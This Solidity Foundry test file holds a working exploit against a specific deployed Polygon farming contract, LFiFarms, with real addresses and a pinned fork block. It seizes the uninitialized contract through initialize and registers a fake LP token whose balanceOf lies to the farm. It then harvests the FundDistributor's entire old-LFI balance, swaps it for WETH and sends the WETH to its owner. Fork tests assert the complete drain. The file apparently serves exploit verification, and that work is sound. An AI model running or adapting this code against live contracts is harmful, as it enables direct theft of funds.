// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface ILFiFarms {
    struct FarmInfo { uint256 accRewardPerShare; uint256 lastRewardTime; uint256 allocPoint; }
    function initialize(address admin, IERC20 rewardToken, IERC20 fundContract) external;
    function createFarm(uint256 allocPoint, IERC20 poolToken) external;
    function setRewardPerSecond(uint256 rewardPerEverySecond, uint256[] calldata fids) external;
    function deposit(uint256 fid, uint256 lpAmount, address benefitor) external;
    function harvest(uint256 fid, address receiver) external;
    function getFarmInfo(uint256 farmId) external view returns (FarmInfo memory);
    function pendingReward(uint256 _fid, address _user) external view returns (uint256);
    function farmLength() external view returns (uint256);
    function reward() external view returns (address);
    function fund() external view returns (address);
}

interface IFundDistributor {
    function requesters(address) external view returns (bool);
    function distributeReward(address _receiver, uint256 _amount) external;
    function rewardToken() external view returns (address);
}

interface IUniPair {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint amount0Out, uint amount1Out, address to, bytes calldata data) external;
}

contract EvilToken is IERC20 {
    string public constant name = "Evil LP";
    string public constant symbol = "EVIL";
    uint8 public constant decimals = 18;
    address public immutable farm;
    mapping(address => uint256) public balances;
    mapping(address => mapping(address => uint256)) public allowances;

    constructor(address _farm) { farm = _farm; }
    function mint(address to, uint256 amt) external { balances[to] += amt; }
    function balanceOf(address who) external view override returns (uint256) {
        if (who == farm) {
            ILFiFarms.FarmInfo memory fi = ILFiFarms(farm).getFarmInfo(0);
            uint256 elapsed = block.timestamp - fi.lastRewardTime;
            return elapsed == 0 ? 1 : elapsed;
        }
        return balances[who];
    }
    function approve(address sp, uint256 amt) external override returns (bool) { allowances[msg.sender][sp] = amt; return true; }
    function transfer(address to, uint256 amt) external override returns (bool) { balances[msg.sender] -= amt; balances[to] += amt; return true; }
    function transferFrom(address from, address to, uint256 amt) external override returns (bool) {
        allowances[from][msg.sender] -= amt; balances[from] -= amt; balances[to] += amt; return true;
    }
}

contract Helper {
    address public constant LFI_FARMS = 0xb28f803A8772E6584A65Ab6dfC535aE6fEf8a0b2;
    address public constant FUND = 0xE6B19e6F421c8a30315C664eE2669470faA43BA4;
    address public constant OLD_LFI = 0xCa7BF3C514d412AC12D10Eff302301A81153F557;
    address public constant WETH = 0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619;
    address public constant PAIR = 0x72CF5ee9ee918a529b25BBcB0372594008178535;

    address public immutable owner;
    EvilToken public immutable evilToken;
    uint256 public immutable expectedAmount;
    uint256 public immutable setupTimestamp;
    bool public executed;

    constructor() {
        require(block.chainid == 137, "wrong chain id");
        owner = msg.sender;
        require(ILFiFarms(LFI_FARMS).farmLength() == 0, "farm already initialized");
        require(ILFiFarms(LFI_FARMS).reward() == address(0), "reward already set");
        require(ILFiFarms(LFI_FARMS).fund() == address(0), "fund already set");
        require(IFundDistributor(FUND).requesters(LFI_FARMS), "LFiFarms not requester");
        uint256 amount = IERC20(OLD_LFI).balanceOf(FUND);
        require(amount > 0, "no old LFI in FundDistributor");
        expectedAmount = amount;
        setupTimestamp = block.timestamp;
        evilToken = new EvilToken(LFI_FARMS);
        ILFiFarms(LFI_FARMS).initialize(address(this), IERC20(OLD_LFI), IERC20(FUND));
        ILFiFarms(LFI_FARMS).createFarm(1, IERC20(address(evilToken)));
        uint256[] memory fids = new uint256[](1);
        fids[0] = 0;
        ILFiFarms(LFI_FARMS).setRewardPerSecond(amount, fids);
        evilToken.mint(address(this), 1);
        evilToken.approve(LFI_FARMS, 1);
        ILFiFarms(LFI_FARMS).deposit(0, 1, address(this));
    }

    function executeHarvestAndSell(uint256 minWethOut) external {
        require(msg.sender == owner, "only owner");
        require(!executed, "already executed");
        require(block.timestamp > setupTimestamp, "wait at least one second");
        require(IERC20(OLD_LFI).balanceOf(address(this)) == 0, "unexpected LFI balance");
        ILFiFarms(LFI_FARMS).harvest(0, address(this));
        uint256 got = IERC20(OLD_LFI).balanceOf(address(this));
        require(got == expectedAmount, "unexpected drained amount");
        (uint112 r0, uint112 r1, ) = IUniPair(PAIR).getReserves();
        require(IUniPair(PAIR).token0() == WETH, "unexpected token0");
        require(IUniPair(PAIR).token1() == OLD_LFI, "unexpected token1");
        uint256 amountInWithFee = got * 9970;
        uint256 out = (amountInWithFee * uint256(r0)) / (uint256(r1) * 10000 + amountInWithFee);
        require(out >= minWethOut, "min WETH out not met");
        require(IERC20(OLD_LFI).transfer(PAIR, got), "LFI transfer failed");
        IUniPair(PAIR).swap(out, 0, address(this), "");
        uint256 wethBal = IERC20(WETH).balanceOf(address(this));
        require(wethBal >= minWethOut, "WETH balance below min");
        require(IERC20(WETH).transfer(owner, wethBal), "WETH transfer failed");
        executed = true;
    }
}

/// @notice Fresh fork verification for EX-171 at Polygon block 99629263 (timestamp 1798149427).
///         Run: FORK_URL=<polygon-rpc> forge test --fork-url $FORK_URL --fork-block-number 99629263 -vv
contract EX171Fork is Test {
    address constant LFI_FARMS = 0xb28f803A8772E6584A65Ab6dfC535aE6fEf8a0b2;
    address constant FUND = 0xE6B19e6F421c8a30315C664eE2669470faA43BA4;
    address constant OLD_LFI = 0xCa7BF3C514d412AC12D10Eff302301A81153F557;
    address constant WETH = 0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619;
    address constant PAIR = 0x72CF5ee9ee918a529b25BBcB0372594008178535;
    uint256 constant PIN = 99629263;
    uint256 constant FUND_BALANCE = 788835094669492672832545;
    uint256 constant EXPECTED_WETH_OUT = 2812006598433472;

    function setUp() public {
        vm.createSelectFork(vm.envString("FORK_URL"), PIN);
    }

    function test_live_state_preconditions() public {
        assertEq(block.chainid, 137);
        assertEq(ILFiFarms(LFI_FARMS).farmLength(), 0);
        assertEq(ILFiFarms(LFI_FARMS).reward(), address(0));
        assertEq(ILFiFarms(LFI_FARMS).fund(), address(0));
        assertTrue(IFundDistributor(FUND).requesters(LFI_FARMS));
        assertFalse(IFundDistributor(FUND).requesters(0xeCbD3C82a3DA282AA2599eA5E73ed7656e215C7F));
        assertEq(IERC20(OLD_LFI).balanceOf(FUND), FUND_BALANCE);
        assertEq(IFundDistributor(FUND).rewardToken(), OLD_LFI);
        (uint112 r0, uint112 r1, ) = IUniPair(PAIR).getReserves();
        emit log_named_uint("reserveWETH", uint256(r0));
        emit log_named_uint("reserveOldLFI", uint256(r1));
        emit log_named_uint("fundOldLFI", FUND_BALANCE);
    }

    function test_same_block_harvest_accrues_zero() public {
        Helper helper = new Helper();
        assertEq(ILFiFarms(LFI_FARMS).pendingReward(0, address(helper)), 0);
        vm.expectRevert(bytes("wait at least one second"));
        helper.executeHarvestAndSell(EXPECTED_WETH_OUT);
    }

    function test_full_exploit_fresh_pin() public {
        uint256 g0 = gasleft();
        Helper helper = new Helper();
        uint256 gasSetup = g0 - gasleft();
        emit log_named_uint("gasSetupDeployAndInit", gasSetup);
        assertEq(IERC20(OLD_LFI).balanceOf(FUND), FUND_BALANCE);
        assertEq(ILFiFarms(LFI_FARMS).pendingReward(0, address(helper)), 0);

        vm.warp(block.timestamp + 7);
        vm.roll(block.number + 1);
        uint256 pending = ILFiFarms(LFI_FARMS).pendingReward(0, address(helper));
        assertEq(pending, FUND_BALANCE);
        emit log_named_uint("pendingAfter7s", pending);

        uint256 ownerWethBefore = IERC20(WETH).balanceOf(address(this));
        uint256 g1 = gasleft();
        helper.executeHarvestAndSell(EXPECTED_WETH_OUT);
        uint256 gasExecute = g1 - gasleft();
        emit log_named_uint("gasHarvestAndSell", gasExecute);
        uint256 wethOut = IERC20(WETH).balanceOf(address(this)) - ownerWethBefore;
        assertEq(wethOut, EXPECTED_WETH_OUT);
        assertEq(IERC20(OLD_LFI).balanceOf(FUND), 0);
        assertEq(IERC20(OLD_LFI).balanceOf(address(helper)), 0);
        assertEq(IERC20(OLD_LFI).balanceOf(PAIR), 2130559430045993212192945 + FUND_BALANCE);
        emit log_named_uint("oldLFIDrained", FUND_BALANCE);
        emit log_named_uint("WETHOut", wethOut);
        emit log_named_uint("gasTotalMeasured", gasSetup + gasExecute);
    }
}
